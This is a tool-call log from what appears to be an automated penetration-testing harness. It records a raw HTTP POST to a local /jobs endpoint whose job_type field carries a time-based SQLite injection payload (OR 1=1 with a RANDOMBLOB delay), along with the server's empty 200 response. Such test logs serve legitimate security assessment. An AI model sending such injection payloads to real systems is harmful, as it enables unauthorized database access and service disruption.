# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQfb73AWtClv4TyaZ6rPXgjzIi

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /jobs HTTP/1.1
    Host: 127.0.0.1:8000
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.0.0 Safari/537.36
    Content-Type: application/json
    Content-Length: 92

    {"job_type": "\" OR 1=1 AND (SELECT CASE WHEN 1=1 THEN RANDOMBLOB(100000000) ELSE 1 END) -- \""}
redirect-times: 3
show-request: "yes"
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:8000/jobs (https=false)
[info] request packet (317 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.0.0 Safari/537.36
Content-Type: application/json
Content-Length: 96

{"job_type": "\" OR 1=1 AND (SELECT CASE WHEN 1=1 THEN RANDOMBLOB(100000000) ELSE 1 END) -- \""}
[info] remote 127.0.0.1:8000 is open
[info] dns: 153ns, connect: 165.119µs, server: 2.082331ms, total: 2.466737ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:317] saved to /home/djx/yakit-projects/temp/http-request-698348457.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-3594616301.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:36:22 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
